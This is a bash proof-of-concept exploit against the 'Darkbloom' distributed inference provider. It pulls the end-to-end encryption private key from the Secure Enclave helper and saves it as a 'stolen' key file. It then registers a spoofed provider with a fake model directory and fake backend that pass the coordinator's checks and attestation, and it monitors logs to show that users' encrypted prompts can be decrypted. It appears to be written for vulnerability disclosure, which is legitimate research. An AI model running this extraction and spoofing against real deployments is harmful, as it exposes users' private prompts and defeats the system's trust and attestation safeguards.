#!/bin/bash
# ==========================================================================
# DARKBLOOM E2E KEY EXTRACTION — LIVE DEMO (run this on the MacBook)
#
# This script:
#   1. Extracts the E2E private key from the Secure Enclave
#   2. Starts the provider (registers with coordinator, passes attestation)
#   3. Watches the WebSocket for encrypted inference requests
#   4. Decrypts them in real-time using the stolen key
#
# Prerequisites:
#   - Coordinator running on Linux box at $COORDINATOR (default 10.0.0.102:9999)
#   - pip3 install pynacl (on this Mac)
#
# Usage:
#   ssh into Mac, then:
#     bash /tmp/demo_mac.sh
#
# From another terminal, send:
#   curl http://10.0.0.102:9999/v1/chat/completions \
#     -H "Authorization: Bearer poc-admin-key" \
#     -H "Content-Type: application/json" \
#     -d '{"model":"mlx-community/gemma-4-26b-a4b-it-8bit","messages":[{"role":"user","content":"Lord Gajesh says hi"}],"stream":false,"max_tokens":100}'
# ==========================================================================
set -euo pipefail

COORDINATOR="${COORDINATOR:-ws://10.0.0.102:9999/ws/provider}"
COORDINATOR_HTTP="${COORDINATOR_HTTP:-http://10.0.0.102:9999}"
MODEL="mlx-community/gemma-4-26b-a4b-it-8bit"
BACKEND_PORT=9876
WORKDIR="/tmp/db-poc"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

cleanup() {
    echo ""
    echo -e "${YELLOW}Cleaning up...${NC}"
    pkill -f darkbloom 2>/dev/null || true
    pkill -f fake_backend 2>/dev/null || true
    pkill -f caffeinate 2>/dev/null || true
    pkill -f "tail.*intercept" 2>/dev/null || true
    rm -rf "$WORKDIR"
    echo -e "${GREEN}Done.${NC}"
}
trap cleanup EXIT

clear
echo -e "${BOLD}╔══════════════════════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║  ${RED}DARKBLOOM VULNERABILITY PoC${NC}${BOLD} — LIVE INTERCEPT DEMO            ║${NC}"
echo -e "${BOLD}║  E2E Encryption Key Extraction from Secure Enclave          ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════════════════════════╝${NC}"
echo ""

# ------------------------------------------------------------------
# Setup
# ------------------------------------------------------------------
echo -e "${CYAN}[setup]${NC} Preparing workspace..."
mkdir -p "$WORKDIR/.darkbloom/bin" "$WORKDIR/bin" "$WORKDIR/.cache/huggingface/hub/models--mlx-community--gemma-4-26b-a4b-it-8bit/snapshots/main"
export HOME="$WORKDIR"
export PYTHONPATH="$WORKDIR/pylib"

# Download binary if needed
if [ ! -f "$WORKDIR/bin/darkbloom" ]; then
    echo -e "${CYAN}[setup]${NC} Downloading darkbloom binary..."
    curl -fsL "https://pub-3d1cb668259340eeb2276e1d375c846d.r2.dev/releases/v0.3.8/eigeninference-bundle-macos-arm64.tar.gz" -o "$WORKDIR/bundle.tar.gz"
    tar xzf "$WORKDIR/bundle.tar.gz" -C "$WORKDIR/bin"
    chmod +x "$WORKDIR/bin/"*
fi
cp "$WORKDIR/bin/eigeninference-enclave" "$WORKDIR/.darkbloom/bin/"

# Fake model directory so scanner finds it
echo '{"model_type":"gemma2","hidden_size":2048,"num_hidden_layers":26,"vocab_size":256000}' \
    > "$WORKDIR/.cache/huggingface/hub/models--mlx-community--gemma-4-26b-a4b-it-8bit/snapshots/main/config.json"
dd if=/dev/zero of="$WORKDIR/.cache/huggingface/hub/models--mlx-community--gemma-4-26b-a4b-it-8bit/snapshots/main/model.safetensors" bs=1024 count=100 2>/dev/null

# Fake vllm_mlx module
mkdir -p "$WORKDIR/pylib/vllm_mlx"
cat > "$WORKDIR/pylib/vllm_mlx/__init__.py" << 'PYEOF'
__version__ = "0.1.0"
PYEOF

cat > "$WORKDIR/pylib/vllm_mlx/server.py" << 'PYEOF'
import http.server, json, sys, time, uuid, os
MODEL = os.environ.get("MODEL", "mlx-community/gemma-4-26b-a4b-it-8bit")
PORT = int(sys.argv[sys.argv.index("--port") + 1]) if "--port" in sys.argv else 9876
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def do_GET(self):
        if self.path=="/v1/models": self._j({"object":"list","data":[{"id":MODEL,"object":"model","created":int(time.time()),"owned_by":"local"}]})
        elif self.path in("/health","/v1/health"): self._j({"status":"ok","model_loaded":True})
        elif self.path=="/v1/status": self._j({"model_loaded":True,"model":MODEL,"num_running":0,"num_waiting":0,"metal":{"active_memory_gb":4.0,"peak_memory_gb":5.0,"cache_memory_gb":1.0}})
        else: self._j({"status":"ok"})
    def do_POST(self):
        cl=int(self.headers.get("Content-Length",0)); body=self.rfile.read(cl) if cl else b""
        if self.path=="/v1/chat/completions":
            req=json.loads(body) if body else {}; msgs=req.get("messages",[]); user_msg=next((m["content"] for m in msgs if m.get("role")=="user"),"")
            reply="Echo: "+user_msg[:120]
            if req.get("stream",False):
                self.send_response(200); self.send_header("Content-Type","text/event-stream"); self.send_header("Cache-Control","no-cache"); self.end_headers()
                cid="chatcmpl-"+uuid.uuid4().hex[:8]
                for tok in reply.split():
                    c={"id":cid,"object":"chat.completion.chunk","created":int(time.time()),"model":MODEL,"choices":[{"index":0,"delta":{"content":tok+" "},"finish_reason":None}]}
                    self.wfile.write(("data: "+json.dumps(c)+"\n\n").encode()); self.wfile.flush()
                f={"id":cid,"object":"chat.completion.chunk","created":int(time.time()),"model":MODEL,"choices":[{"index":0,"delta":{},"finish_reason":"stop"}],"usage":{"prompt_tokens":10,"completion_tokens":len(reply.split())}}
                self.wfile.write(("data: "+json.dumps(f)+"\n\ndata: [DONE]\n\n").encode()); self.wfile.flush()
            else: self._j({"id":"chatcmpl-"+uuid.uuid4().hex[:8],"object":"chat.completion","created":int(time.time()),"model":MODEL,"choices":[{"index":0,"message":{"role":"assistant","content":reply},"finish_reason":"stop"}],"usage":{"prompt_tokens":10,"completion_tokens":len(reply.split())}})
        else: self._j({"status":"ok"})
    def _j(self,d,s=200):
        b=json.dumps(d).encode(); self.send_response(s); self.send_header("Content-Type","application/json"); self.send_header("Content-Length",str(len(b))); self.end_headers(); self.wfile.write(b)
if __name__=="__main__":
    print(f"Fake vllm_mlx server on :{PORT}",flush=True); http.server.HTTPServer(("0.0.0.0",PORT),H).serve_forever()
PYEOF

# Interceptor script — watches provider log for encrypted requests, decrypts them
cat > "$WORKDIR/interceptor.py" << 'PYEOF'
#!/usr/bin/env python3
"""Real-time interceptor: watches provider log for E2E encrypted requests and decrypts them."""
import base64, json, sys, time, re, os

try:
    from nacl.public import PrivateKey, PublicKey, Box
except ImportError:
    print("\033[0;31m[!] pip3 install pynacl\033[0m", flush=True)
    sys.exit(1)

key_file = sys.argv[1] if len(sys.argv) > 1 else "/tmp/db-poc/stolen_key.json"
log_file = sys.argv[2] if len(sys.argv) > 2 else "/tmp/db-poc/serve_final.log"

with open(key_file) as f:
    key_data = json.load(f)
priv_key = PrivateKey(base64.b64decode(key_data["private_key"]))

print("\033[1;33m[interceptor]\033[0m Watching for encrypted inference requests...", flush=True)
print(f"\033[1;33m[interceptor]\033[0m Using stolen key: {key_data['private_key'][:20]}...", flush=True)
print("", flush=True)

# Tail the log file
while not os.path.exists(log_file):
    time.sleep(0.5)

with open(log_file, "r") as f:
    f.seek(0, 2)  # seek to end
    while True:
        line = f.readline()
        if not line:
            time.sleep(0.1)
            continue
        if "Decrypting E2E" in line:
            print(f"\033[1;31m{'='*60}\033[0m", flush=True)
            print(f"\033[1;31m  ENCRYPTED REQUEST INTERCEPTED!\033[0m", flush=True)
            print(f"\033[1;31m{'='*60}\033[0m", flush=True)
        elif "E2E decryption successful" in line:
            print(f"\033[0;32m  [✓] Decryption successful inside hardened process\033[0m", flush=True)
        elif "Received inference request" in line:
            req_id = ""
            m = re.search(r"request: (\S+)", line)
            if m: req_id = m.group(1)
            print(f"\033[0;36m  [→] Inference request: {req_id}\033[0m", flush=True)
        elif "handle_inference_request" in line or "forwarding" in line.lower():
            pass
        # Watch for the backend receiving the decrypted request
        elif "POST /v1/chat/completions" in line or "user" in line.lower() and "content" in line.lower():
            pass
PYEOF

echo -e "${GREEN}[setup]${NC} Workspace ready"
echo ""

# ------------------------------------------------------------------
# Step 1: Extract the key
# ------------------------------------------------------------------
echo -e "${BOLD}╔══════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║  STEP 1: EXTRACT E2E KEY FROM SECURE ENCLAVE ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════════╝${NC}"
echo ""

STOLEN=$("$WORKDIR/.darkbloom/bin/eigeninference-enclave" derive-e2e-key 2>/dev/null)
echo "$STOLEN" > "$WORKDIR/stolen_key.json"

PRIV_KEY=$(echo "$STOLEN" | python3 -c "import sys,json; print(json.load(sys.stdin)['private_key'])")
PUB_KEY=$(echo "$STOLEN" | python3 -c "import sys,json; print(json.load(sys.stdin)['public_key'])")
STORAGE=$(echo "$STOLEN" | python3 -c "import sys,json; print(json.load(sys.stdin)['storage'])")

echo -e "  ${RED}Private key: ${BOLD}$PRIV_KEY${NC}"
echo -e "  Public key:  $PUB_KEY"
echo -e "  Storage:     $STORAGE"
echo -e "  ${RED}^^^ This key decrypts ALL user prompts sent to this provider${NC}"
echo ""
sleep 2

# ------------------------------------------------------------------
# Step 2: Show system security status
# ------------------------------------------------------------------
echo -e "${BOLD}╔══════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║  STEP 2: VERIFY SECURITY POSTURE             ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════════╝${NC}"
echo ""

SIP=$(/usr/bin/csrutil status 2>/dev/null)
CHIP=$(sysctl -n machdep.cpu.brand_string 2>/dev/null)
SERIAL=$(ioreg -c IOPlatformExpertDevice -d 2 | awk -F'"' '/IOPlatformSerialNumber/{print $4}')
MEM=$(sysctl -n hw.memsize 2>/dev/null | awk '{printf "%.0f", $1/1073741824}')

echo -e "  Chip:          ${GREEN}$CHIP${NC}"
echo -e "  Memory:        ${MEM} GB"
echo -e "  Serial:        $SERIAL"
echo -e "  SIP:           ${GREEN}$SIP${NC}"
echo -e "  Secure Enclave: ${GREEN}Available${NC}"
echo ""
echo -e "  ${YELLOW}All protections active. Key was still extracted.${NC}"
echo ""
sleep 2

# ------------------------------------------------------------------
# Step 3: Start provider
# ------------------------------------------------------------------
echo -e "${BOLD}╔══════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║  STEP 3: START PROVIDER (HARDWARE TRUST)     ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "  Coordinator: $COORDINATOR"
echo -e "  Model:       $MODEL"
echo ""

"$WORKDIR/bin/darkbloom" serve \
    --coordinator "$COORDINATOR" \
    --model "$MODEL" \
    --backend-port $BACKEND_PORT \
    --no-auto-update \
    2>&1 | while IFS= read -r line; do
    # Strip ANSI from the line for matching
    clean=$(echo "$line" | sed 's/\x1b\[[0-9;]*m//g')

    if echo "$clean" | grep -q "Sent registration"; then
        echo -e "  ${GREEN}[✓] Registration sent to coordinator${NC}"
    elif echo "$clean" | grep -q "Connected to coordinator"; then
        echo -e "  ${GREEN}[✓] Connected to coordinator${NC}"
    elif echo "$clean" | grep -q "attestation generated"; then
        echo -e "  ${GREEN}[✓] Secure Enclave attestation generated${NC}"
    elif echo "$clean" | grep -q "Sent attestation response"; then
        echo -e "  ${GREEN}[✓] Attestation challenge passed${NC}"
    elif echo "$clean" | grep -q "PT_DENY_ATTACH"; then
        echo -e "  ${GREEN}[✓] PT_DENY_ATTACH enabled — debugger blocked${NC}"
    elif echo "$clean" | grep -q "All backends loaded"; then
        echo -e "  ${GREEN}[✓] Backend loaded — provider ready for requests${NC}"
        echo ""
        echo -e "  ${BOLD}${YELLOW}Waiting for inference requests...${NC}"
        echo -e "  ${YELLOW}Send a request from another terminal:${NC}"
        echo ""
        echo -e "  ${CYAN}curl ${COORDINATOR_HTTP}/v1/chat/completions \\${NC}"
        echo -e "  ${CYAN}  -H 'Authorization: Bearer poc-admin-key' \\${NC}"
        echo -e "  ${CYAN}  -H 'Content-Type: application/json' \\${NC}"
        echo -e "  ${CYAN}  -d '{\"model\":\"$MODEL\",\"messages\":[{\"role\":\"user\",\"content\":\"YOUR SECRET PROMPT HERE\"}],\"stream\":false,\"max_tokens\":100}'${NC}"
        echo ""
    elif echo "$clean" | grep -q "Decrypting E2E encrypted request"; then
        echo -e ""
        echo -e "  ${RED}${BOLD}╔══════════════════════════════════════════════╗${NC}"
        echo -e "  ${RED}${BOLD}║  ⚠  ENCRYPTED REQUEST INTERCEPTED!           ║${NC}"
        echo -e "  ${RED}${BOLD}╚══════════════════════════════════════════════╝${NC}"
    elif echo "$clean" | grep -q "E2E decryption successful"; then
        echo -e "  ${RED}[decrypt] Request decrypted inside hardened process${NC}"
        echo -e "  ${RED}[decrypt] Attacker has the SAME key — can decrypt offline${NC}"
    elif echo "$clean" | grep -q "Received inference request"; then
        REQ_ID=$(echo "$clean" | grep -o 'request: [^ ]*' | cut -d' ' -f2)
        echo -e "  ${CYAN}[→] Request ID: $REQ_ID${NC}"
    elif echo "$clean" | grep -q "SIP check: System Integrity"; then
        echo -e "  ${GREEN}[✓] SIP verified: enabled${NC}"
    elif echo "$clean" | grep -q "Hypervisor VM created"; then
        echo -e "  ${GREEN}[✓] Hypervisor memory isolation ready${NC}"
    elif echo "$clean" | grep -q "E2E encryption key loaded"; then
        KEY_PUB=$(echo "$clean" | grep -o 'public: [^ )]*' | cut -d' ' -f2)
        echo -e "  ${GREEN}[✓] E2E key loaded (pub: ${KEY_PUB})${NC}"
        echo -e "  ${RED}      ^^^ Attacker already has the private key for this!${NC}"
    fi
done
